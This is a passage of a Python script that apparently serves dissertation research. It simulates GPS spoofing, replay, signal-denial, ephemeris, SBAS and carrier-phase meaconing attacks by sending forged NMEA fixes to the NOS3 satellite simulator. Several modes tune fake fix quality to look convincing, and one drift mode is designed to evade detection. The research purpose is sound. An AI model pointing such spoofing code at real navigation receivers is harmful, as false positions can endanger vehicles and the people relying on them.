                tx   = self._transmit_nmea([sentence])
                event = SpoofEvent(
                    timestamp=now.isoformat() + "Z",
                    mode=SpoofMode.REPLAY.value,
                    spoofed_fix=true.to_dict(), true_fix=true.to_dict(),
                    delta_lat=0, delta_lon=0, delta_alt=0, delta_time_s=0,
                    drift_rate_m_per_s=0,
                    nmea_sentences=[sentence], ubx_packets=[],
                    transmitted=tx,
                    notes=f"replayed sentence {i+1}/{len(sentences_file)} from file",
                )
                self.logger.record(event)
                time.sleep(interval_s)
        else:
            logging.info("Generating synthetic capture then replaying (no file provided)")
            captured_fixes: list[GPSFix] = []
            for i in range(10):
                now = datetime.now(timezone.utc)
                fix = self._true_fix(now)
                fix.num_satellites = random.randint(10, 14)
                captured_fixes.append(fix)
                time.sleep(0.1)

            logging.info("Captured %d fixes; replaying after delay...", len(captured_fixes))
            time.sleep(2.0)

            for i, fix in enumerate(captured_fixes):
                now  = datetime.now(timezone.utc)
                true = self._true_fix(now)
                stale_sentences = self.nmea.all_sentences(fix)   # stale timestamps

                # Use removesuffix (Python 3.9+) for safe single-Z stripping
                fix_dt = datetime.fromisoformat(
                    fix.timestamp.removesuffix("Z")
                ).replace(tzinfo=timezone.utc)
                stale_age_s = (now - fix_dt).total_seconds()

                tx = self._transmit_nmea(stale_sentences)

                event = SpoofEvent(
                    timestamp=now.isoformat() + "Z",
                    mode=SpoofMode.REPLAY.value,
                    spoofed_fix=fix.to_dict(), true_fix=true.to_dict(),
                    delta_lat=0, delta_lon=0, delta_alt=0,
                    delta_time_s=round(stale_age_s, 3),
                    drift_rate_m_per_s=0,
                    nmea_sentences=stale_sentences, ubx_packets=[],
                    transmitted=tx,
                    notes=f"replayed stale fix {i+1}/{len(captured_fixes)}; stale by {stale_age_s:.2f}s",
                )
                self.logger.record(event)
                time.sleep(interval_s)

    def signal_loss(self, duration_s: float = 30.0, interval_s: float = 1.0) -> None:
        """
        Simulate GPS signal denial — send invalid (no-fix) NMEA sentences.
        The receiver loses its position fix and falls back to dead reckoning
        or enters a safe mode.
        """
        logging.info("=== GPS Signal Loss / Denial: duration=%.0fs ===", duration_s)

        t_start = time.monotonic()
        step = 0
        while (elapsed := time.monotonic() - t_start) < duration_s:
            now  = datetime.now(timezone.utc)
            true = self._true_fix(now)

            no_fix = GPSFix(
                timestamp=now.isoformat() + "Z",
                latitude=0.0, longitude=0.0, altitude=0.0,
                fix_quality=0, fix_type=0,
                num_satellites=0, hdop=99.9,
            )

            self._record_and_send(
                SpoofMode.SIGNAL_LOSS, no_fix, true,
                dt_s=elapsed,
                notes=f"signal denial step {step}; fix_quality=0, num_sv=0",
            )
            step += 1
            time.sleep(interval_s)

    def ephemeris_attack(self, target_lat: float, target_lon: float) -> None:
        """
        Inject manipulated GPS satellite ephemeris data.
        In a real attack, this would cause the receiver's navigation processor
        to compute incorrect pseudoranges, resulting in a biased position solution.
        Logged as structured attack events for dissertation evaluation.
        """
        logging.info("=== Ephemeris Attack: target (%.4f, %.4f) ===", target_lat, target_lon)
        constellation = EphemerisSpoofer.spoof_constellation(target_lat, target_lon)

        now  = datetime.now(timezone.utc)
        true = self._true_fix(now)

        # For simulation: inject a full NMEA fix to the target position
        spoofed = GPSFix(
            timestamp=now.isoformat() + "Z",
            latitude=target_lat,
            longitude=target_lon,
            altitude=self.ref_alt,
            num_satellites=len(constellation),
            hdop=0.8,  # artificially good HDOP to appear convincing
            fix_quality=1,
        )

        self._record_and_send(
            SpoofMode.EPHEMERIS, spoofed, true,
            notes=f"Ephemeris-biased position; {len(constellation)} PRNs manipulated",
        )

        # Log ephemeris records separately as structured records
        for eph in constellation:
            self.logger._fh.write(
                json.dumps({"_ephemeris_record": eph}) + "\n"
            )
            self.logger._fh.flush()
        logging.info("Logged %d manipulated ephemeris records", len(constellation))

    def sbas_spoof(self, duration_s: float = 30.0, interval_s: float = 2.0) -> None:
        """
        Inject false SBAS/WAAS correction messages.
        SBAS (Satellite-Based Augmentation System) provides differential corrections
        that improve GPS accuracy.  Spoofed corrections bias the position solution
        while appearing to improve fix quality (DGPS mode).
        """
        logging.info("=== SBAS/WAAS Spoofing: duration=%.0fs ===", duration_s)

        t_start = time.monotonic()
        step = 0
        while (elapsed := time.monotonic() - t_start) < duration_s:
            now  = datetime.now(timezone.utc)
            true = self._true_fix(now)

            # SBAS spoof: claim DGPS fix quality (2) with small position bias
            bias_lat = self.ref_lat + random.gauss(0, 0.0005)
            bias_lon = self.ref_lon + random.gauss(0, 0.0005)

            spoofed = GPSFix(
                timestamp=now.isoformat() + "Z",
                latitude=bias_lat,
                longitude=bias_lon,
                altitude=self.ref_alt,
                fix_quality=2,      # DGPS fix — appears higher quality than standard GPS
                num_satellites=random.randint(10, 14),
                hdop=round(random.uniform(0.5, 0.9), 1),   # very good HDOP (looks convincing)
            )

            self._record_and_send(
                SpoofMode.SBAS_SPOOF, spoofed, true,
                dt_s=elapsed,
                notes=(
                    f"SBAS/WAAS correction spoofed; "
                    f"fix_quality=DGPS; step {step}; "
                    f"bias {self._haversine_m(self.ref_lat, self.ref_lon, bias_lat, bias_lon):.1f}m"
                ),
            )
            step += 1
            time.sleep(interval_s)

    def carrier_phase_attack(self, duration_s: float = 30.0, interval_s: float = 1.0) -> None:
        """
        Simulate a carrier-phase meaconing attack.

        In carrier-phase spoofing (also called meaconing), the attacker captures
        the genuine GPS signal and re-transmits it with a slight delay and very high
        power, overcoming the genuine signal in the receiver's tracking loop.

        Characteristics:
          - Artificially very low HDOP (0.2–0.4) — the spoofed signal looks
            more precise than any genuine fix
          - Extremely high SNR (55–65 dB) in the GSV sentence
          - Position appears to match the true position initially, then slowly
            drifts as the attacker introduces a controlled path delay
          - fix_quality reported as DGPS (2) to appear high-confidence

        STRIDE classification: Spoofing + Tampering
        MITRE ATT&CK for ICS: T0856 (Spoof Reporting Message)
        """
        logging.info("=== Carrier-Phase Meaconing Attack: duration=%.0fs ===", duration_s)

        t_start = time.monotonic()
        step = 0
        # Slow controlled drift introduced by the path-delay manipulation
        drift_rate_deg_per_s = 0.000005
        heading_rad = math.radians(270.0)  # westward drift

        while (elapsed := time.monotonic() - t_start) < duration_s:
            now  = datetime.now(timezone.utc)
            true = self._true_fix(now)

            # Small controlled drift (much slower than gradual_drift to evade detection)
            dlat = drift_rate_deg_per_s * math.cos(heading_rad) * elapsed
            dlon = drift_rate_deg_per_s * math.sin(heading_rad) * elapsed

            spoofed = GPSFix(
                timestamp=now.isoformat() + "Z",
                latitude=self.ref_lat + dlat,
                longitude=self.ref_lon + dlon,
                altitude=self.ref_alt,
                num_satellites=random.randint(12, 16),
                hdop=round(random.uniform(0.2, 0.4), 2),   # unrealistically good HDOP
                vdop=round(random.uniform(0.3, 0.5), 2),
                fix_quality=2,   # DGPS — high-confidence appearance
            )

            dist_m = self._haversine_m(self.ref_lat, self.ref_lon,
                                       spoofed.latitude, spoofed.longitude)
            self._record_and_send(
                SpoofMode.CARRIER_PHASE, spoofed, true,
                dt_s=elapsed,
                notes=(
                    f"carrier-phase meaconing; step {step}; "
                    f"hdop={spoofed.hdop}; cumulative drift {dist_m:.2f}m; "
                    f"high-SNR GSV sentences transmitted"
                ),
                carrier_phase=True,
            )
            step += 1
            time.sleep(interval_s)

    # ---- lifecycle ----

    def close(self) -> None:
        self.logger.close()
        if self._sock:
            self._sock.close()


# ---------------------------------------------------------------------------
# Configuration loader
# ---------------------------------------------------------------------------

def load_config(config_path: str) -> dict:
    if yaml is None:
        logging.warning("PyYAML not installed — cannot load config file. Using defaults.")
        return {}
    path = Path(config_path)
    if not path.exists():
        logging.warning("Config file not found: %s — using defaults", config_path)
        return {}
    with open(path, "r", encoding="utf-8") as f:
        cfg = yaml.safe_load(f) or {}
    logging.info("Loaded configuration from %s", config_path)
    return cfg


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------

def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(
        description="GPS Spoofing & Telemetry Replay Attack — NOS3 Simulation",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__,
    )
    p.add_argument("--mode", type=str, default="gradual_drift",
                    choices=[m.value for m in SpoofMode],
                    help="Spoofing mode (default: gradual_drift)")
    p.add_argument("--duration", type=float, default=60.0,
                    help="Attack duration in seconds")
    p.add_argument("--interval", type=float, default=1.0,
                    help="Inter-fix interval in seconds")
    p.add_argument("--drift-rate", type=float, default=0.00001,
                    help="Drift rate in degrees/second (gradual_drift)")
    p.add_argument("--heading", type=float, default=45.0,
                    help="Drift heading in degrees (gradual_drift)")
    p.add_argument("--lat", type=float, default=51.4545,
                    help="Target latitude (sudden_jump / ephemeris / sbas_spoof)")
    p.add_argument("--lon", type=float, default=-2.5879,
                    help="Target longitude (sudden_jump / ephemeris)")
    p.add_argument("--time-offset", type=float, default=3600.0,
                    help="Time offset in seconds (time_spoof)")
    p.add_argument("--capture-file", type=str, default=None,
                    help="Path to captured NMEA telemetry file for replay mode")
    p.add_argument("--gps-host", type=str, default=DEFAULT_GPS_HOST,
                    help="42 Simulator GPS host")
    p.add_argument("--gps-port", type=int, default=DEFAULT_GPS_PORT,
                    help="42 Simulator GPS port")
    p.add_argument("--ubx", action="store_true",
                    help="Also send UBX binary protocol packets (u-blox M8 format)")
    p.add_argument("--config", type=str, default=None,
                    help="Path to YAML config file")
    p.add_argument("--dry-run", action="store_true",
                    help="Generate spoofed data but do not transmit")
    p.add_argument("--log-dir", type=str, default=None,
                    help="Directory for attack logs")
    p.add_argument("-v", "--verbose", action="store_true",
                    help="Enable debug-level logging")
    return p.parse_args()


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------

def main() -> None:
    args = parse_args()

    logging.basicConfig(
        level=logging.DEBUG if args.verbose else logging.INFO,
        format=LOG_FMT,
        datefmt=LOG_DATE,
    )

    cfg = {}
    if args.config:
        cfg = load_config(args.config)

    gps_cfg = cfg.get("gps_spoofing", {})
    net_cfg = cfg.get("nos3_network", {})
    mit_cfg = cfg.get("mitigations", {})

    gps_host = net_cfg.get("gps_sim_host", args.gps_host)
    gps_port = net_cfg.get("gps_sim_port", args.gps_port)
    log_dir  = Path(args.log_dir or gps_cfg.get("log_dir", "../logs"))

    ref_lat = gps_cfg.get("ref_latitude",  REF_LATITUDE)
    ref_lon = gps_cfg.get("ref_longitude", REF_LONGITUDE)
    ref_alt = gps_cfg.get("ref_altitude",  REF_ALTITUDE)

    attack = GPSSpoofingAttack(
        gps_host=gps_host,
        gps_port=gps_port,
        ref_lat=ref_lat,
        ref_lon=ref_lon,
        ref_alt=ref_alt,
        dry_run=args.dry_run,
        log_dir=log_dir,
        use_ubx=args.ubx,
        mitigations=mit_cfg,
    )

    logging.info("=" * 60)
    logging.info("GPS SPOOFING ATTACK SIMULATION")
    logging.info("Target     : %s:%d", gps_host, gps_port)
    logging.info("Mode       : %s", args.mode)
    logging.info("Dry-run    : %s", args.dry_run)
    logging.info("UBX        : %s", args.ubx)
    logging.info("Ref pos    : (%.4f, %.4f, %.0fm)", ref_lat, ref_lon, ref_alt)
    logging.info("Mitigations: anomaly_detection=%s (thresh=%.5f°)",
                 attack.anomaly_enabled, attack.pos_delta_thresh)
    logging.info("=" * 60)

    try:
        if args.mode == SpoofMode.GRADUAL_DRIFT.value:
            attack.gradual_drift(
                duration_s=args.duration,
                drift_rate_deg_per_s=args.drift_rate,
                heading_deg=args.heading,
                interval_s=args.interval,
            )
        elif args.mode == SpoofMode.SUDDEN_JUMP.value:
            attack.sudden_jump(args.lat, args.lon)
        elif args.mode == SpoofMode.TIME_SPOOF.value:
            attack.time_spoof(
                offset_seconds=args.time_offset,
                duration_s=args.duration,
                interval_s=args.interval,
            )
        elif args.mode == SpoofMode.REPLAY.value:
            attack.replay_attack(
                capture_file=args.capture_file,
                duration_s=args.duration,
                interval_s=args.interval,
            )
        elif args.mode == SpoofMode.SIGNAL_LOSS.value:
            attack.signal_loss(
                duration_s=args.duration,
                interval_s=args.interval,
            )
        elif args.mode == SpoofMode.EPHEMERIS.value:
            attack.ephemeris_attack(args.lat, args.lon)
        elif args.mode == SpoofMode.SBAS_SPOOF.value:
            attack.sbas_spoof(
                duration_s=args.duration,
                interval_s=args.interval,
            )
        elif args.mode == SpoofMode.CARRIER_PHASE.value:
            attack.carrier_phase_attack(
                duration_s=args.duration,
                interval_s=args.interval,
            )
    except KeyboardInterrupt:
        logging.info("Attack interrupted by user")
    finally:
        attack.close()


if __name__ == "__main__":
    main()
